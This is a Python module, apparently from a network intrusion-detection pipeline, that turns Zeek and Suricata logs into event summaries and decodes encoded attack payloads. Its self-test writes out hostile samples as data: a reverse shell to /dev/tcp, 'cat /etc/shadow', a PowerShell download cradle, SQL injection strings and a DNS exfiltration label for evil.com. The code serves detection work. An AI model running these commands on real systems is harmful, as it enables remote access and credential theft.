"""Shared Zeek-records -> events logic for stream.py (live) and day_ingest.py (whole competition days).
events(recs, window) takes {log_name: [zeek json records]} for one time window and returns
[(signature tuple, one-line event text, packet ts)]. The signature is what verdicts are cached/shared on:
DNS -> registered domain + qtype, HTTP -> method + path + UA, auth logs -> account pattern, connections -> per-source
summaries (scans/sweeps keep the source host; ordinary traffic shares one verdict per service mix)."""
import base64, binascii, collections, gzip, json, os, re, urllib.parse, zlib

# ---- decode layer (docs/V5-PLAN.md): make encoded payloads readable before the model sees them; never removes anything
def _printable(b):
    return len(b) >= 8 and sum(32 <= x < 127 or x in (9, 10, 13) for x in b) >= 0.9 * len(b)


def _b64(tok):
    for f in (base64.b64decode, base64.urlsafe_b64decode):
        try:
            b = f(tok + "=" * (-len(tok) % 4))
        except (binascii.Error, ValueError):
            continue
        for unz in (lambda x: x, gzip.decompress, zlib.decompress):  # base64 of gzip/deflate is a common wrapper
            try:
                u = unz(b)
            except Exception:
                continue
            if _printable(u):
                return u.decode("latin-1")
        if len(b) >= 16 and b[1:2] == b"\x00" and _printable(b[::2]):  # PowerShell -EncodedCommand: UTF-16LE
            return b.decode("utf-16-le", "replace")
    return None


def decode(text, limit=400):
    """Readable form of an encoded payload, or None when nothing decodes. Up to 2 rounds (double encoding), size-capped."""
    out = text
    for _ in range(2):
        before = out
        if re.search(r"%[0-9A-Fa-f]{2}", out) or ("+" in out and "=" in out):
            out = urllib.parse.unquote_plus(out)
        def sub_b64(m):
            d = _b64(m.group(0))
            return f"[b64:{d}]" if d else m.group(0)
        out = re.sub(r"(?<![A-Za-z0-9+/_-])[A-Za-z0-9+/_-]{16,}={0,2}", sub_b64, out)
        out = re.sub(r"eyJ[A-Za-z0-9_-]+\.(eyJ[A-Za-z0-9_-]+)\.[A-Za-z0-9_-]*",  # JWT: show the claims, not the signature
                     lambda m: f"[jwt:{_b64(m.group(1)) or m.group(0)}]", out)
        out = re.sub(r"(?<![0-9A-Fa-f])(?:[0-9A-Fa-f]{2}){12,}(?![0-9A-Fa-f])",
                     lambda m: f"[hex:{bytes.fromhex(m.group(0)).decode('latin-1')}]" if _printable(bytes.fromhex(m.group(0))) else m.group(0), out)
        if out == before:
            break
    return out[:limit] if out != text else None


def decode_dns_label(q):
    """DNS tunnelling: long labels that are hex or base32 of readable text."""
    for lab in q.split("."):
        if len(lab) < 20:
            continue
        for f in (lambda x: bytes.fromhex(x), lambda x: base64.b32decode(x.upper() + "=" * (-len(x) % 8))):
            try:
                b = f(lab)
            except (binascii.Error, ValueError):
                continue
            if _printable(b):
                return b.decode("latin-1")[:200]
    return None


def shape_of(body):
    """Signature part for a request body: random tokens and numbers normalised, so login/form POSTs share a verdict."""
    s_ = re.sub(r"\b(?=[A-Za-z0-9_-]*\d)(?=[A-Za-z0-9_-]*[A-Za-z])[A-Za-z0-9_-]{16,}\b", "T", body)
    return re.sub(r"[0-9a-f]{8,}|\d+", "N", s_)[:40]


def ssh_session(fp):
    """JA4SSH (cXsY_cXsY_cXsY: mode payload length, packet counts, ACK counts; client/server) -> session type.
    Small symmetric payloads with many packets = someone typing; >= 1000-byte modes = bulk transfer."""
    m = re.match(r"c(\d+)s(\d+)_c(\d+)s(\d+)_c(\d+)s(\d+)", fp or "")
    if not m:
        return None
    cl, sl, cp, sp, _, _ = map(int, m.groups())
    if max(cl, sl) >= 1000:
        return "file-transfer"
    if 16 <= cl <= 100 and 16 <= sl <= 100 and cp + sp >= 5:
        return "interactive"
    return "other"


def fv(r, *keys):
    return " ".join(f"{k.split('.')[-1]}={r[k]}" for k in keys if r.get(k) not in (None, "", "-", []))


def ep(r):
    return f"{r.get('id.orig_h')}:{r.get('id.orig_p')} -> {r.get('id.resp_h')}:{r.get('id.resp_p')}"


APP = {"ftp": ("user", "command", "arg", "reply_code"), "smtp": ("helo", "mailfrom", "rcptto", "subject"),
       "ntlm": ("username", "domainname", "success"), "kerberos": ("request_type", "client", "service", "success"),
       "rdp": ("cookie", "result"), "ldap_search": ("base_object", "filter"), "dce_rpc": ("endpoint", "operation")}
BORING_MIME = re.compile(r"^(text/(html|plain|json|css|xml)|image/|application/(xml|ocsp|font|javascript|json)|None$)")


CAPTURE_NOISE = {"tunnel_max_changes_per_connection_exceeded"}  # VXLAN capture fabric, not attacker activity (V5-PLAN #4)
WELL_KNOWN = {1433, 3306, 3389, 5432, 5985, 5986, 6379, 8080, 8443, 9200}


# ---- S2 (V8-PLAN.md): signature coarsening for HTTP content discovery. One unit per URL lets one feroxbuster run mint
# 1.4M signatures (quals) and a spoofed-browser enumerator 4.4M (inv3). Day-wide, a (source, method, UA) group that is a
# known scan tool or requests > ENUM_MIN_PATHS distinct paths has its path collapsed to "<enum>" + extension class;
# the body shape stays in the signature, so SQLi/command payloads keep their own verdicts.
ENUM_MIN_PATHS = 500  # busiest legitimate updaters seen: Windows Update ~350, apt ~290 distinct paths/day (inv3)
SCAN_UA = re.compile(r"^(gobuster|sqlmap|wpscan|nikto|hydra|masscan|ffuf|feroxbuster|dirbuster|nuclei|fuzz faster u fool|"
                     r"mozilla/5\.0 \(compatible; nmap)", re.I)
EXT = {"php", "asp", "aspx", "jsp", "html", "htm", "js", "txt", "bak", "old", "zip", "tar", "gz", "sql", "xml", "json",
       "conf", "cgi", "pl", "py", "sh", "env", "git", "log", "ini", "cfg", "inc", "swp", "cgi", "do", "action"}


def src_ip(src):
    return src.rsplit(":", 1)[0] if src and src.count(":") == 1 else src  # "ip:port" -> ip; IPv6 left alone


def http_group(sig, src):
    """(source, method, UA) of an HTTP request signature (list form), else None."""
    if sig[0] == "HTTP" and len(sig) >= 4 and sig[1] != "PRI":
        return (src_ip(src), sig[1], sig[3])
    return None


def enum_groups(pairs):
    """pairs: iterable of (signature list, src) for a whole day -> set of groups to coarsen."""
    paths = collections.defaultdict(set)
    for sig, src in pairs:
        g = http_group(sig, src)
        if g:
            paths[g].add(sig[2])
    return {g for g, ps in paths.items() if len(ps) > ENUM_MIN_PATHS or SCAN_UA.match(g[2] or "")}


def coarsen(sig, src, groups):
    """Signature list -> coarsened signature list (unchanged unless its group is in groups)."""
    g = http_group(sig, src)
    if not g or g not in groups:
        return sig
    m = re.search(r"\.([A-Za-z0-9]{1,6})$", sig[2] or "")
    ext = m.group(1).lower() if m else ""
    tmpl = "<enum>" + ("." + ext if ext in EXT else ".other" if ext else "")
    return ["HTTP", sig[1], tmpl, sig[3]] + list(sig[4:]) + ([] if SCAN_UA.match(sig[3] or "") else [g[0]])


def priority(sig, text):
    """Lower = classified sooner when the queue backs up (e.g. the burst of new signatures at start-up)."""
    t = sig[0]
    if t == "CONN":
        return 0 if sig[1] != "normal" else 2
    if t in ("NTLM", "SSH", "RDP", "KERBEROS", "DCE_RPC", "LDAP_SEARCH", "SMTP", "FTP", "NOTICE", "PROTO-MISMATCH", "FILE", "ALERT"):
        return 0
    if t == "DNS":
        q = text.split("query=", 1)[1].split(" ", 1)[0]
        return 0 if len(q) > 50 else 2
    if t == "HTTP":
        return 0 if (" POST " in text or re.search(r"status_code=(401|403|404|500)", text)) else 1
    return 1


def conn_kind(n_ports, n_hosts):
    return "port-scan" if n_ports > 50 else "host-sweep" if n_hosts > 20 else "normal"


def conn_events(conn, window=5):
    """CONN-SUMMARY events from one window's conn.log records (also used by plant.py on planted flows)."""
    ev = []
    # long-lived connections are found day-wide by context.py: one pcap file is only ~2-3 min of traffic
    fan = collections.defaultdict(lambda: {"n": 0, "hosts": set(), "ports": collections.Counter(), "st": collections.Counter(), "ts": 0,
                                           "out": 0, "in": 0, "dur": 0.0})
    for r in conn:  # one summary per source host per window: this is where scans show up
        f = fan[r.get("id.orig_h")]
        f["n"] += 1; f["hosts"].add(r.get("id.resp_h")); f["ports"][f"{r.get('id.resp_p')}/{r.get('proto')}"] += 1
        f["st"][r.get("conn_state")] += 1; f["ts"] = max(f["ts"], r["ts"])
        f["out"] += r.get("orig_bytes") or 0; f["in"] += r.get("resp_bytes") or 0; f["dur"] = max(f["dur"], r.get("duration") or 0)
    for src, f in fan.items():
        kind = conn_kind(len(f["ports"]), len(f["hosts"]))
        top = ",".join(p for p, _ in f["ports"].most_common(4))
        svc = tuple(sorted({p for p, _ in f["ports"].most_common(6) if int(p.split("/")[0]) < 1024
                            or int(p.split("/")[0]) in WELL_KNOWN})[:3])  # ephemeral ports change every window
        # scans/sweeps keep the source host in the signature; ordinary traffic shares a verdict per service mix
        ev.append((("CONN", kind, src) if kind != "normal" else ("CONN", kind, svc),
                   f"CONN-SUMMARY {src} made {f['n']} connections to {len(f['hosts'])} hosts on {len(f['ports'])} distinct "
                   f"ports in {window:.0f}s; top ports {top}; states " + ",".join(f"{s}:{n}" for s, n in f["st"].most_common(3))
                   + f"; bytes out={f['out']} in={f['in']}; longest {f['dur']:.0f}s", f["ts"]))
    return ev


def events(recs, window=5):
    ev = []
    for r in recs["http"]:
        if r.get("method") == "PRI":  # HTTP/2 connection preface seen by Zeek's HTTP/1 parser (V6 A2)
            ev.append((("HTTP", "PRI", r.get("id.resp_p")), f"HTTP {ep(r)} cleartext HTTP/2 (h2c, no TLS) connection preface "
                       f"to TCP port {r.get('id.resp_p')}", r["ts"]))
            continue
        url = f"{r.get('host','')}{r.get('uri','')}"
        path = re.sub(r"\?.*", "", "/" + url.split("/", 1)[1] if "/" in url else url)
        raw = (r.get("post_body") or "").replace("\n", " ")         # ingest.zeek logs the first 512 bytes of request bodies
        dec = decode(raw) if raw else None
        body = raw[:200]
        shape = shape_of(dec or raw)                                   # body shape in the signature: SQLi != a normal form post
        uri_dec = decode(r.get("uri", "")) if "?" in r.get("uri", "") else None
        ev.append((("HTTP", r.get("method"), path[-60:], r.get("user_agent", "")[:40]) + ((shape,) if shape else ()),
                   f"HTTP {ep(r)} {r.get('method','')} {url} " + fv(r, "status_code", "user_agent", "request_body_len")
                   + (f" body={body!r}" if body else "") + (f" decoded={dec!r}" if dec else "")
                   + (f" uri_decoded={uri_dec!r}" if uri_dec else ""), r["ts"]))
    j4 = {x.get("uid"): x.get("ja4ssh") for x in recs["ja4ssh"] if x.get("ja4ssh") and x["ja4ssh"] != "c0s0_c0s0_c0s0"}
    for r in recs["ssh"]:
        sess = ssh_session(j4.get(r.get("uid")))
        ev.append((("SSH", r.get("client"), r.get("auth_success")) + ((sess,) if sess else ()),
                   f"SSH {ep(r)} " + fv(r, "auth_success", "auth_attempts", "client", "server", "hassh", "hasshServer")
                   + (f" session={sess} ja4ssh={j4[r.get('uid')]}" if sess else ""), r["ts"]))
    for name, keep in APP.items():
        for r in recs[name]:
            key = re.sub(r"\d+$", "*", str(r.get(keep[0])))
            ev.append(((name.upper(), key, r.get("id.resp_p")), f"{name.upper()} {ep(r)} " + fv(r, *keep), r["ts"]))
    dns = collections.OrderedDict()  # one event per (client, query, type) per window, with a count
    for r in recs["dns"]:
        if r.get("query"):
            k = (r.get("id.orig_h"), r["query"], r.get("qtype_name"))
            if k in dns:
                dns[k][1] += 1
            else:
                dns[k] = [r, 1]
    for (_, q, qt), (r, n) in dns.items():
        dom = ".".join(q.rstrip(".").split(".")[-2:])
        dl = decode_dns_label(q)
        ev.append((("DNS", dom, qt), f"DNS {r.get('id.orig_h')} -> {r.get('id.resp_h')} query={q} "
                   + fv(r, "qtype_name", "rcode_name", "answers") + (f" count={n}" if n > 1 else "")
                   + (f" label_decoded={dl!r}" if dl else ""), r["ts"]))
    weird = collections.OrderedDict()  # one event per (name, src, dst) per window, with a count
    for r in recs["weird"]:
        if r.get("name") in CAPTURE_NOISE:
            continue
        if r.get("id.resp_p") in (443, 8443) and ("HTTP" in (r.get("name") or "").upper() or r.get("name") == "line_terminated_with_single_CR"):
            continue  # V6 A1: ingest.zeek also tries HTTP on TLS ports; on real TLS its complaints are meaningless
        k = (r.get("name"), r.get("id.orig_h"), r.get("id.resp_h"))
        weird[k] = [weird[k][0], weird[k][1] + 1] if k in weird else [r["ts"], 1]
    for (name, a_, b_), (ts, n) in weird.items():
        ev.append((("WEIRD", name), f"WEIRD {a_} -> {b_} name={name}" + (f" count={n}" if n > 1 else ""), ts))
    for r in recs["notice"]:  # Zeek's own detections (brute force, SQLi, bad certs, traceroute, Windows shells)
        src, dst = r.get("src") or r.get("id.orig_h"), r.get("dst") or r.get("id.resp_h")
        ev.append((("NOTICE", r.get("note")), f"NOTICE {src} -> {dst} " + fv(r, "note", "msg", "sub"), r["ts"]))
    mism = collections.OrderedDict()  # protocol on a port that doesn't speak it (e.g. non-HTTP on 80: shells, C2)
    for r in recs["analyzer"]:
        if not r.get("id.orig_h"):  # file analyzers (e.g. PE parse errors) have no connection
            continue
        if r.get("analyzer_name") == "HTTP" and r.get("id.resp_p") in (443, 8443):
            continue  # ingest.zeek also tries HTTP on TLS ports (to catch cleartext C2); on real TLS that fails by design
        k = (r.get("id.orig_h"), r.get("id.resp_h"), r.get("id.resp_p"), r.get("analyzer_name"), (r.get("failure_reason") or "")[:40])
        mism[k] = [mism[k][0], mism[k][1] + 1] if k in mism else [r["ts"], 1]
    for (a_, b_, port, an, why), (ts, n) in mism.items():
        ev.append((("PROTO-MISMATCH", an, f"{b_}:{port}"), f"PROTO-MISMATCH {a_} -> {b_}:{port} expected={an} failure={why}"
                   + (f" count={n}" if n > 1 else ""), ts))
    yr = {x["fuid"]: x for x in recs["yara"]}  # day_ingest.py: YARA scan of files Zeek extracted (V6 B6)
    for r in recs["files"]:  # transferred files; skip page/asset/cert noise (60k+ text/html etc. per day)
        mime = str(r.get("mime_type"))
        if BORING_MIME.match(mime):
            continue
        tx, rx = (r.get("id.orig_h"), r.get("id.resp_h")) if r.get("is_orig") else (r.get("id.resp_h"), r.get("id.orig_h"))
        y = yr.get(r.get("fuid"), {})
        rules = tuple(sorted(y.get("yara", [])))
        ev.append((("FILE", mime, r.get("source")) + ((rules,) if rules else ()), f"FILE {tx} -> {rx} via {r.get('source')} mime={mime} "
                   + fv(r, "filename", "seen_bytes") + (f" sha256={y['sha256'][:16]}" if y else "")
                   + (f" yara={','.join(rules)}" if rules else ""), r["ts"]))
    tls = collections.OrderedDict()  # one event per (client, server name, port, validation) per window
    for r in recs["ssl"]:
        k = (r.get("id.orig_h"), r.get("id.resp_h"), r.get("server_name"), r.get("id.resp_p"), r.get("validation_status"))
        tls[k] = [tls[k][0], tls[k][1] + 1] if k in tls else [r, 1]
    certs = {x.get("fingerprint"): x for x in recs["x509"]}
    for (a_, b_, sni, port, val), (r, n) in tls.items():
        dom = ".".join(sni.rstrip(".").split(".")[-2:]) if sni else "(no SNI)"
        c = certs.get((r.get("cert_chain_fps") or [None])[0], {})  # leaf certificate (V6 B3)
        cn = lambda dn: (re.search(r"CN=([^,]+)", dn or "") or [None, None])[1]
        selfsig = bool(c) and c.get("certificate.subject") == c.get("certificate.issuer")
        days = round((c["certificate.not_valid_after"] - c["certificate.not_valid_before"]) / 86400) if c.get("certificate.not_valid_after") else None
        cert = (f" cert_subject={cn(c.get('certificate.subject'))} cert_issuer={cn(c.get('certificate.issuer'))}"
                f"{' self_signed=true' if selfsig else ''} cert_days={days}") if c else ""
        ev.append((("SSL", dom, port, val, r.get("ja4"), selfsig), f"SSL {a_} -> {b_}:{port} " + fv(r, "server_name", "version", "established",
                   "validation_status", "ja4", "ja4s") + cert + (f" count={n}" if n > 1 else ""), r["ts"]))
    h2, smb = collections.OrderedDict(), collections.OrderedDict()  # Suricata protocol records (V6 B1)
    for r in recs["suricata_proto"]:
        if r.get("event_type") == "http":
            h = r["http"]; k = (r.get("src_ip"), r.get("dest_ip"), r.get("dest_port"), h.get("url"), h.get("http_method"))
            h2[k] = [h2[k][0], h2[k][1] + 1] if k in h2 else [r, 1]
        elif r.get("event_type") == "smb":
            m = r["smb"]; k = (r.get("src_ip"), r.get("dest_ip"), m.get("command"), m.get("share"), m.get("filename"))
            smb[k] = [smb[k][0], smb[k][1] + 1] if k in smb else [r, 1]
    for (a_, b_, port, url, meth), (r, n) in h2.items():
        h = r["http"]
        ev.append((("H2", re.sub(r"\d+", "N", url or "")[:60], meth, h.get("http_content_type")),
                   f"H2 {a_}:{r.get('src_port')} -> {b_}:{port} HTTP/2 request method={meth} path={url} "
                   + " ".join(f"{k}={h[k]}" for k in ("http_content_type", "status", "http_user_agent", "hostname") if h.get(k))
                   + (f" count={n}" if n > 1 else ""), r["ts"]))
    for (a_, b_, cmd, share, fn), (r, n) in smb.items():
        ext = os.path.splitext(fn or "")[1].lower()[:8]
        ev.append((("SMB", cmd, re.sub(r"^\\\\[^\\]+", "", share or ""), ext),
                   f"SMB {a_} -> {b_}:{r.get('dest_port')} command={cmd} share={share} file={fn} status={r['smb'].get('status')}"
                   + (f" count={n}" if n > 1 else ""), r["ts"]))
    alerts = collections.OrderedDict()  # Suricata alerts (day_ingest.py), one event per (signature, src, dst) per window
    for r in recs["suricata"]:
        a = r.get("alert", {})
        k = (a.get("signature"), r.get("src_ip"), r.get("dest_ip"), r.get("dest_port"))
        alerts[k] = [alerts[k][0], alerts[k][1] + 1] if k in alerts else [r, 1]
    for (sig_, a_, b_, port), (r, n) in alerts.items():
        a = r.get("alert", {})
        ev.append((("ALERT", sig_), f"ALERT {a_}:{r.get('src_port')} -> {b_}:{port} suricata=\"{sig_}\" category=\"{a.get('category')}\" "
                   f"severity={a.get('severity')}" + (f" count={n}" if n > 1 else ""), r["ts"]))
    ev += conn_events(recs["conn"], window)
    return ev


if __name__ == "__main__":  # self-test of the decode layer: python3 events_lib.py
    assert decode("name=Customer%27+AND+EXTRACTVALUE%287843%2CCONCAT%28") == "name=Customer' AND EXTRACTVALUE(7843,CONCAT("
    assert decode("q=%2527union%2520select") == "q='union select"                       # double URL-encoding
    assert "whoami && id" in decode("cmd=" + base64.b64encode(b"whoami && id; uname -a").decode())
    assert "IEX (New-Object" in decode("-enc " + base64.b64encode("IEX (New-Object Net.WebClient)".encode("utf-16-le")).decode())
    jwt = "eyJhbGciOiJIUzI1NiJ9." + base64.urlsafe_b64encode(b'{"user":"admin","role":"root"}').decode().rstrip("=") + ".sig"
    assert '"role":"root"' in decode("token=" + jwt)
    assert "bash -i >& /dev/tcp" in decode("p=" + base64.b64encode(gzip.compress(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")).decode())
    assert "cat /etc/shadow" in decode("x=" + b"cat /etc/shadow; id".hex())
    assert decode("plain text, nothing encoded") is None and decode("_token=gFFBNNYsiNXCgCNKMibCNXFlvXjifS") is None
    assert decode_dns_label(b"secret-exfil-data-here".hex() + ".evil.com") == "secret-exfil-data-here"
    assert shape_of("_token=gFFBNNYsiNX1CgCNKMibCNX&_task=login") == shape_of("_token=Zb3OciIznUNyNohmlKDmBQpH&_task=login")
    assert shape_of("name=x' AND EXTRACTVALUE(1,2)") != shape_of("name=x&email=y")
    sig = lambda p, ua="feroxbuster/2.13.1": ["HTTP", "GET", p, ua]
    day = [(sig(f"/w{i}.php"), "10.0.0.9:4444") for i in range(10)] + [(sig(f"/p{i}", "Mozilla/5.0 (X11"), "10.0.0.7")
                                                                       for i in range(600)]
    day += [(sig(f"/u{i}", "Windows-Update-Agent"), "10.100.1.2") for i in range(300)]
    G = enum_groups(day)
    assert G == {("10.0.0.9", "GET", "feroxbuster/2.13.1"), ("10.0.0.7", "GET", "Mozilla/5.0 (X11")}, G
    assert coarsen(sig("/admin.php"), "10.0.0.9:1", G) == ["HTTP", "GET", "<enum>.php", "feroxbuster/2.13.1"]
    assert coarsen(sig("/x", "Mozilla/5.0 (X11"), "10.0.0.7", G) == ["HTTP", "GET", "<enum>", "Mozilla/5.0 (X11", "10.0.0.7"]
    assert coarsen(sig("/u1", "Windows-Update-Agent"), "10.100.1.2", G) == sig("/u1", "Windows-Update-Agent")  # below limit
    assert coarsen(sig("/a.weird9") + ["name=N' or N=N"], "10.0.0.9", G) == ["HTTP", "GET", "<enum>.other", "feroxbuster/2.13.1", "name=N' or N=N"]
    assert coarsen(["DNS", "x.com", "A"], "10.0.0.9", G) == ["DNS", "x.com", "A"]
    print("events_lib decode self-test: ok")
